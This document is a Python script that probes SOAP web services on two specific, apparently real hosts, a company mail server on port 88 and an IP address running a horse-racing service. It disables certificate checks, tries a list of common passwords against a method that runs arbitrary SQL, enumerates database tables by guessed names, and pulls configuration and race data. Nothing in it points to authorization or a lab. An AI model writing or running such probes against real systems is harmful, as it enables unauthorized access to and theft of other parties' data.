#!/usr/bin/env python3
"""Probe KSK HK SQL service + Horse Racing service."""
import urllib.request, re, ssl

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE

def soap_call(url, action, inner_xml, timeout=15):
    body = f"""<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <{action} xmlns="http://tempuri.org/">
      {inner_xml}
    </{action}>
  </soap:Body>
</soap:Envelope>"""
    req = urllib.request.Request(url, data=body.encode(),
        headers={'Content-Type': 'text/xml; charset=utf-8',
                 'SOAPAction': f'"http://tempuri.org/{action}"'})
    try:
        r = urllib.request.urlopen(req, timeout=timeout)
        return r.status, r.read().decode('utf-8', 'ignore')
    except Exception as e:
        return None, str(e)

# ============================================================
# KSK HK SQL Service
# ============================================================
HOST = "http://mail.kskhk.com:88/Service1.asmx"
print("=== KSK HK SQL Service (mail.kskhk.com:88) ===")

print("\n--- GetSingle: password test ---")
for pwd in ['', '123456', 'admin', 'sa', 'password', 'ksk', 'kskhk', 'hk', 'mail', 'erp', 'sql', 'pass', 'test', '1', '123']:
    status, resp = soap_call(HOST, "GetSingle",
        f"<strPWD>{pwd}</strPWD><strSQL>SELECT @@VERSION</strSQL>")
    if status == 200 and resp:
        m = re.search(r'<GetSingleResult[^>]*>(.*?)</GetSingleResult>', resp, re.DOTALL)
        result = m.group(1) if m else "(no result)"
        if result and len(result.strip()) > 5:
            print(f"  PWD='{pwd}': {result[:300]}")
        else:
            print(f"  PWD='{pwd}': EMPTY")
    else:
        print(f"  PWD='{pwd}': HTTP {status}")

print("\n--- GetMaxBillCode test ---")
status, resp = soap_call(HOST, "GetMaxBillCode",
    "<strPWD></strPWD><BillName>Invoice</BillName><CompanyID>1</CompanyID>")
m = re.search(r'<GetMaxBillCodeResult[^>]*>(.*?)</GetMaxBillCodeResult>', resp or "")
print(f"  Invoice: {m.group(1) if m else 'no result'}")

print("\n--- GetMaxID table discovery ---")
for tbl in ['Users', 'Customer', 'Employee', 'Staff', 'Goods', 'Inventory',
            'SalesOrder', 'Products', 'Accounts', 'Supplier', 'Vendor', 'Order']:
    status, resp = soap_call(HOST, "GetMaxID",
        f"<strPWD></strPWD><FieldName>ID</FieldName><TableName>{tbl}</TableName>")
    if status == 200 and resp:
        m = re.search(r'<GetMaxIDResult[^>]*>(.*?)</GetMaxIDResult>', resp, re.DOTALL)
        val = m.group(1) if m else "?"
        if val != "0" and val != "?":
            print(f"  {tbl}: max ID = {val}")

# ============================================================
# Horse Racing Service
# ============================================================
HOST2 = "http://114.199.76.51:8080/Service1.asmx"
print("\n\n=== Horse Racing Service (114.199.76.51:8080) ===")

print("\n--- Now() ---")
status, resp = soap_call(HOST2, "Now", "")
if status == 200 and resp:
    m = re.search(r'<NowResult[^>]*>(.*?)</NowResult>', resp, re.DOTALL)
    print(f"  Server time: {m.group(1) if m else '?'}")

print("\n--- GetConfig ---")
for inner in ['', '<configType>all</configType>', '<type>0</type>', '<cfgName>Race</cfgName>']:
    status, resp = soap_call(HOST2, "GetConfig", inner)
    print(f"  '{inner[:40]}': status={status}")

print("\n--- GetLastHour ---")
status, resp = soap_call(HOST2, "GetLastHour", "")
if status == 200 and resp:
    m = re.search(r'<GetLastHourResult[^>]*>(.*?)</GetLastHourResult>', resp, re.DOTALL)
    print(f"  Result: {m.group(1)[:300] if m else resp[:300]}")
else:
    print(f"  Status: {status}")

print("\n--- GetRace ---")
for inner in ['<raceId>1</raceId>', '<raceIndex>1</raceIndex>', '<date>2026-06-15</date>']:
    status, resp = soap_call(HOST2, "GetRace", inner)
    print(f"  '{inner[:40]}': status={status}")
    if status == 200 and resp:
        m = re.search(r'<GetRaceResult[^>]*>(.*?)</GetRaceResult>', resp, re.DOTALL)
        val = m.group(1) if m else resp[:300]
        print(f"    Result: {val[:200]}")

print("\n--- GetRaceByRaceIndex ---")
status, resp = soap_call(HOST2, "GetRaceByRaceIndex", "<raceIndex>1</raceIndex>")
if status == 200 and resp:
    m = re.search(r'<GetRaceByRaceIndexResult[^>]*>(.*?)</GetRaceByRaceIndexResult>', resp, re.DOTALL)
    print(f"  Result: {m.group(1)[:500] if m else resp[:300]}")
else:
    print(f"  Status: {status}")

print("\nDone.")
